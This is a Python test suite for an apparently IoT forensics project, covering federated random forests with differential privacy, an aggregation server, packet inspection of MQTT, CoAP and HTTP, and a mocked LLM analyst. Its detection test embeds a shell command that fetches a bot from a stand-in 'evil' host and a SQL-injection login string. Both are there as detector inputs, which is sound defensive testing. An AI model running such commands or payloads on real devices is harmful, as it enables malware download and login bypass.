# tests/test_federated.py
# FedForensic — Unit & Artifact Tests for Phase 7 (Non-IID FL + DP + HTTP Server + Live Sniffer + IoT Ports)
# Run:  pytest tests/test_federated.py -v
# Author: Harshal

import io
import json
import os
import sys

import joblib
import numpy as np
import pandas as pd
import pytest
from sklearn.ensemble import RandomForestClassifier

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)

from src import fl_server
from src.federated import (
    EDGE_NODE_PROFILES,
    EPSILON,
    FederatedForestClassifier,
    add_dp_noise_to_forest,
    fedavg_random_forest,
    split_into_clients,
    train_local_model,
)
from src.parser import ML_FEATURES, compute_flow_features, get_pcap_summary
from src.sniffer import analyze_packet_batch, packet_to_flow_record


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------

def _synthetic_dataset(n_rows: int = 210, n_classes: int = 7, seed: int = 0):
    rng = np.random.default_rng(seed)
    X = pd.DataFrame(rng.normal(size=(n_rows, len(ML_FEATURES))), columns=ML_FEATURES)
    y = pd.Series([i % n_classes for i in range(n_rows)])
    return X, y


class _StubScaler:
    def transform(self, X):
        return np.asarray(X, dtype=float)


class _StubMaster:
    classes_ = list(range(7))

    def predict(self, X):
        return np.array([i % 7 for i in range(len(X))])

    def predict_proba(self, X):
        return np.full((len(X), 7), 1.0 / 7.0)


# ---------------------------------------------------------------------------
# 1. Non-IID Federated Learning Unit Tests
# ---------------------------------------------------------------------------

class TestFederatedFunctions:
    def test_non_iid_split_matches_edge_profiles(self):
        X, y = _synthetic_dataset(210, n_classes=7)
        clients = split_into_clients(X, y, n_clients=5, seed=42, verbose=False, non_iid=True)
        assert len(clients) == 5
        assert sum(len(xc) for xc, _ in clients) == 210
        for i, (xc, yc) in enumerate(clients):
            assert len(xc) == len(yc)
            assert list(xc.columns) == ML_FEATURES
            assert set(yc.unique()).issubset(set(EDGE_NODE_PROFILES[i]["classes"]))

    def test_train_local_model_returns_expected_trees(self):
        X, y = _synthetic_dataset(100, n_classes=4)
        m = train_local_model(1, X, y, n_trees=10, round_idx=1, verbose=False)
        assert isinstance(m, RandomForestClassifier)
        assert len(m.estimators_) == 10

    def test_add_dp_noise_modifies_leaves_and_normalizes(self):
        X, y = _synthetic_dataset(120, n_classes=4)
        m = train_local_model(1, X, y, n_trees=5, round_idx=1, verbose=False)
        noisy = add_dp_noise_to_forest(m, epsilon=2.0, seed=99)

        assert len(noisy.estimators_) == len(m.estimators_)
        changed = False
        for orig_tree, noisy_tree in zip(m.estimators_, noisy.estimators_):
            is_leaf = noisy_tree.tree_.children_left == -1
            leaf_vals = noisy_tree.tree_.value[is_leaf]
            assert np.all(leaf_vals >= 0.0)
            row_sums = leaf_vals.sum(axis=2)
            assert np.allclose(row_sums, 1.0, atol=1e-6)
            if not np.allclose(orig_tree.tree_.value[is_leaf], leaf_vals):
                changed = True
        assert changed

    def test_add_dp_noise_rejects_non_positive_epsilon(self):
        X, y = _synthetic_dataset(60, n_classes=3)
        m = train_local_model(1, X, y, n_trees=3, verbose=False)
        with pytest.raises(ValueError):
            add_dp_noise_to_forest(m, epsilon=0.0)

    def test_class_aware_fedavg_handles_disjoint_non_iid_clients(self):
        X, y = _synthetic_dataset(210, n_classes=7)
        clients = split_into_clients(X, y, n_clients=5, seed=7, verbose=False, non_iid=True)
        r1_models = [
            train_local_model(i + 1, xc, yc, n_trees=4, round_idx=1, verbose=False)
            for i, (xc, yc) in enumerate(clients)
        ]
        # Verify individual node has strictly fewer than 7 classes
        assert len(r1_models[0].classes_) < 7

        g1 = fedavg_random_forest(r1_models)
        assert isinstance(g1, FederatedForestClassifier)
        assert g1.n_estimators == 20
        assert len(g1.estimators_) == 20

        r2_models = [
            train_local_model(i + 1, xc, yc, n_trees=3, round_idx=2, verbose=False)
            for i, (xc, yc) in enumerate(clients)
        ]
        g2 = fedavg_random_forest(r2_models, existing_global=g1)
        assert g2.n_estimators == 35

        preds = g2.predict(X.iloc[:15])
        proba = g2.predict_proba(X.iloc[:15])
        assert len(preds) == 15
        assert proba.shape == (15, 7)
        assert np.allclose(proba.sum(axis=1), 1.0, atol=1e-5)


# ---------------------------------------------------------------------------
# 2. HTTP FL Aggregation Server Route Logic Tests
# ---------------------------------------------------------------------------

class TestFLServerRoutes:
    def test_submit_updates_and_aggregate_directly(self, monkeypatch, tmp_path):
        X, y = _synthetic_dataset(90, n_classes=7)
        clients = split_into_clients(X, y, n_clients=2, seed=11, verbose=False, non_iid=False)
        m1 = train_local_model(1, clients[0][0], clients[0][1], n_trees=3, verbose=False)
        m2 = train_local_model(2, clients[1][0], clients[1][1], n_trees=3, verbose=False)

        # Avoid touching global test CSVs or overwriting models/model_federated_http.joblib
        monkeypatch.setattr(fl_server, "_get_test_data", lambda: (X.iloc[:20], y.iloc[:20]))
        monkeypatch.setattr(fl_server, "_BASE", str(tmp_path))
        os.makedirs(tmp_path / "models", exist_ok=True)

        def _to_bytes(model):
            buf = io.BytesIO()
            joblib.dump(model, buf)
            return buf.getvalue()

        r_reset = fl_server.reset(expected_clients=2)
        assert r_reset["expected_clients"] == 2

        r1 = fl_server._process_update(
            node_id=1, round_idx=1, n_samples=45, raw_data_bytes=1024, epsilon=2.0,
            payload=_to_bytes(m1),
        )
        assert r1["accepted"] is True
        assert r1["round_aggregated"] is False

        r2 = fl_server._process_update(
            node_id=2, round_idx=1, n_samples=45, raw_data_bytes=1024, epsilon=2.0,
            payload=_to_bytes(m2),
        )
        assert r2["accepted"] is True
        assert r2["round_aggregated"] is True
        assert r2["round_summary"]["total_trees"] == 6
        assert 0.0 <= r2["round_summary"]["accuracy"] <= 1.0

        st = fl_server.status()
        assert st["privacy_audit"]["raw_rows_transmitted"] == 0
        assert st["global_trees"] == 6
        assert fl_server.health()["current_round"] == 2


# ---------------------------------------------------------------------------
# 3. Federated Artifact Tests
# ---------------------------------------------------------------------------

class TestFederatedArtifacts:
    def test_federated_results_json_schema_and_values(self):
        path = os.path.join(ROOT, "data", "processed", "federated_results.json")
        assert os.path.exists(path), "Run python src/federated.py to generate federated_results.json"
        with open(path) as f:
            data = json.load(f)

        assert data["config"]["n_clients"] == 5
        assert data["config"]["n_rounds"] == 3
        assert data["config"]["total_trees"] == 200
        assert data["config"]["epsilon"] == EPSILON
        assert "Non-IID" in data["config"]["partitioning"]
        assert len(data["local_nodes"]) == 5
        assert data["privacy_accuracy_tradeoff"]["federation_gain_pct"] > 20.0
        assert len(data["round_history"]) == 3
        assert data["round_history"][-1]["total_trees"] == 200

    def test_federated_http_audit_plot_and_model_exist(self):
        assert os.path.exists(os.path.join(ROOT, "models", "model_federated.joblib"))
        assert os.path.exists(os.path.join(ROOT, "data", "processed", "plot_11_federated_comparison.png"))
        assert os.path.exists(os.path.join(ROOT, "data", "processed", "fl_http_summary.json"))


# ---------------------------------------------------------------------------
# 4. Deep Packet Inspection (DPI), Live Sniffer & Ollama AI Analyst Tests
# ---------------------------------------------------------------------------

def _build_mqtt_connect(client_id: str = "sensor-gw-1") -> bytes:
    cid = client_id.encode("utf-8")
    var_hdr = b"\x00\x04MQTT\x04\x02\x00\x3c" + len(cid).to_bytes(2, "big") + cid
    return b"\x10" + bytes([len(var_hdr)]) + var_hdr


def _build_mqtt_publish(topic: str, message: str) -> bytes:
    tb = topic.encode("utf-8")
    mb = message.encode("utf-8")
    body = len(tb).to_bytes(2, "big") + tb + mb
    return b"\x30" + bytes([len(body)]) + body


def _build_coap_post(segments: list, payload: bytes = b"") -> bytes:
    # Ver=1, Type=CON(0), TKL=0 -> 0x40; Code=POST(0x02); MsgID=0x1234
    hdr = bytearray([0x40, 0x02, 0x12, 0x34])
    prev_opt = 0
    for seg in segments:
        sb = seg.encode("utf-8")
        delta = 11 - prev_opt  # Option 11 = Uri-Path
        prev_opt = 11
        hdr.append((delta << 4) | len(sb))
        hdr.extend(sb)
    if payload:
        hdr.append(0xFF)
        hdr.extend(payload)
    return bytes(hdr)


class TestDPIAndSniffer:
    def test_mqtt_and_coap_dpi_on_nonstandard_ports(self):
        # Use non-standard TCP port 9999 & UDP port 9000 to prove real DPI (not port heuristics)
        mqtt_key = ("192.168.1.50", "192.168.1.10", 6, 49152, 9999)
        mqtt_pkts = [
            {"time": 1.0, "size": 90, "header": 40, "flags": 0x18, "direction": "fwd",
             "payload": _build_mqtt_connect("plc-edge-01")},
            {"time": 2.0, "size": 120, "header": 40, "flags": 0x18, "direction": "fwd",
             "payload": _build_mqtt_publish("factory/plc/cmd", "/bin/sh -c wget http://evil/bot")},
        ]
        mqtt_feat = compute_flow_features(mqtt_key, mqtt_pkts)
        assert mqtt_feat["_is_mqtt"] == 1
        assert mqtt_feat["_dpi_verified"] == 1
        assert mqtt_feat["_dpi_protocol"] == "MQTT"
        assert "CONNECT" in mqtt_feat["_dpi_mqtt_packets"]
        assert "PUBLISH" in mqtt_feat["_dpi_mqtt_packets"]
        assert "factory/plc/cmd" in mqtt_feat["_dpi_mqtt_topics"]
        assert "Shell/Botnet command" in mqtt_feat["_dpi_payload_alerts"]

        coap_key = ("192.168.1.60", "192.168.1.10", 17, 50000, 9000)
        coap_pkts = [
            {"time": 2.0, "size": 72, "header": 28, "flags": 0, "direction": "fwd",
             "payload": _build_coap_post(["firmware", "ota"], b"v2")},
        ]
        coap_feat = compute_flow_features(coap_key, coap_pkts)
        assert coap_feat["_is_coap"] == 1
        assert coap_feat["_dpi_verified"] == 1
        assert coap_feat["_dpi_protocol"] == "CoAP"
        assert "/firmware/ota" in coap_feat["_dpi_coap_uris"]

        http_key = ("10.0.0.9", "10.0.0.2", 6, 44444, 8088)
        http_pkts = [
            {"time": 3.0, "size": 140, "header": 40, "flags": 0x18, "direction": "fwd",
             "payload": b"GET /login?user=' OR '1'='1 HTTP/1.1\r\nHost: iot\r\n\r\n"},
        ]
        http_feat = compute_flow_features(http_key, http_pkts)
        assert http_feat["HTTP"] == 1.0
        assert http_feat["_dpi_protocol"] == "HTTP"
        assert "SQL injection pattern" in http_feat["_dpi_payload_alerts"]

        summary = get_pcap_summary(pd.DataFrame([mqtt_feat, coap_feat, http_feat]))
        assert summary["dpi_verified"] == 3
        assert summary["mqtt_dpi_verified"] == 1
        assert summary["coap_dpi_verified"] == 1
        assert summary["http_dpi_verified"] == 1
        assert "factory/plc/cmd" in summary["mqtt_topics"]
        assert "/firmware/ota" in summary["coap_uris"]
        assert "Shell/Botnet command" in summary["dpi_alerts"]

    def test_sniffer_batch_analysis_with_scapy_packets_and_dpi(self):
        from scapy.all import IP, TCP, UDP

        p1 = IP(src="10.0.0.5", dst="10.0.0.1") / TCP(sport=12345, dport=1883, flags="PA") / _build_mqtt_publish("home/lock", "unlock")
        p1.time = 1000.0
        p2 = IP(src="10.0.0.6", dst="10.0.0.1") / UDP(sport=22222, dport=5683) / _build_coap_post(["sensors", "temp"])
        p2.time = 1000.5

        parsed = packet_to_flow_record(p1)
        assert parsed is not None
        assert parsed[0][2] == 6

        df = analyze_packet_batch(
            [p1, p2],
            models={"master": _StubMaster(), "scaler": _StubScaler()},
        )
        assert len(df) == 2
        for col in ML_FEATURES:
            assert col in df.columns
        assert set(["predicted", "confidence", "kill_chain_stage", "severity"]).issubset(df.columns)
        assert int(df["_is_mqtt"].sum()) == 1
        assert int(df["_is_coap"].sum()) == 1
        assert int(df["_dpi_verified"].sum()) == 2


class TestOllamaAnalyst:
    def test_build_forensic_context_includes_dpi_and_kill_chain(self):
        from src.llm_analyst import build_forensic_context

        ctx = build_forensic_context(
            kill_chain={"Exfiltration": {"stage": 5, "count": 12, "confidence": 0.91, "severity": 9}},
            total_flows=100,
            attack_count=12,
            threat_level="CRITICAL",
            avg_confidence=0.91,
            pcap_info={
                "flow_count": 10,
                "pkt_count": 40,
                "dpi_verified": 3,
                "mqtt_flows": 2,
                "mqtt_dpi_verified": 2,
                "coap_flows": 1,
                "coap_dpi_verified": 1,
                "mqtt_topics": ["factory/plc/cmd"],
                "coap_uris": ["/firmware/ota"],
                "dpi_alerts": ["Shell/Botnet command"],
            },
        )
        assert "CRITICAL" in ctx
        assert "Stage 5 (Exfiltration)" in ctx
        assert "factory/plc/cmd" in ctx
        assert "/firmware/ota" in ctx
        assert "Shell/Botnet command" in ctx

    def test_ollama_status_and_explain_mocked(self, monkeypatch):
        from src import llm_analyst
        from dashboard import server as soc_server

        class _MockResp:
            def __init__(self, payload):
                self._payload = payload

            def raise_for_status(self):
                return None

            def json(self):
                return self._payload

        monkeypatch.setattr(
            llm_analyst.requests,
            "get",
            lambda *a, **kw: _MockResp({"models": [{"name": "llama3.2:latest"}]}),
        )
        monkeypatch.setattr(
            llm_analyst.requests,
            "post",
            lambda *a, **kw: _MockResp({"message": {"content": "Stage 5 exfiltration detected via MQTT."}}),
        )

        st = soc_server.ai_status()
        assert st["online"] is True
        assert "llama3.2:latest" in st["models"]

        req = soc_server.AIExplainRequest(
            model="llama3.2:latest",
            threat_level="CRITICAL",
            total_flows=50,
            attack_count=10,
            avg_confidence=0.9,
            kill_chain={"Exfiltration": {"stage": 5, "count": 10, "confidence": 0.9, "severity": 9}},
        )
        out = soc_server.ai_explain(req)
        assert out["ok"] is True
        assert "exfiltration" in out["explanation"].lower()

    def test_ollama_offline_returns_graceful_error(self, monkeypatch):
        import requests as req_lib
        from src import llm_analyst

        def _fail(*a, **kw):
            raise req_lib.exceptions.ConnectionError("refused")

        monkeypatch.setattr(llm_analyst.requests, "get", _fail)
        monkeypatch.setattr(llm_analyst.requests, "post", _fail)

        st = llm_analyst.get_ollama_status()
        assert st["online"] is False
        res = llm_analyst.explain_attack_with_ollama("llama3.2", "context")
        assert res["ok"] is False
        assert "ollama serve" in res["error"].lower()

        assert llm_analyst._normalize_ollama_url("0.0.0.0:11434") == "http://127.0.0.1:11434"
        assert llm_analyst._normalize_ollama_url("127.0.0.1") == "http://127.0.0.1:11434"

    def test_soc_federated_endpoints(self):
        from dashboard import server as soc_server

        fed = soc_server.federated_summary()
        assert fed["config"]["n_clients"] == 5
        assert len(fed["local_nodes"]) == 5
        assert fed["plot_url"] == "/api/federated/plot"
        plot_resp = soc_server.federated_plot()
        assert os.path.exists(plot_resp.path)
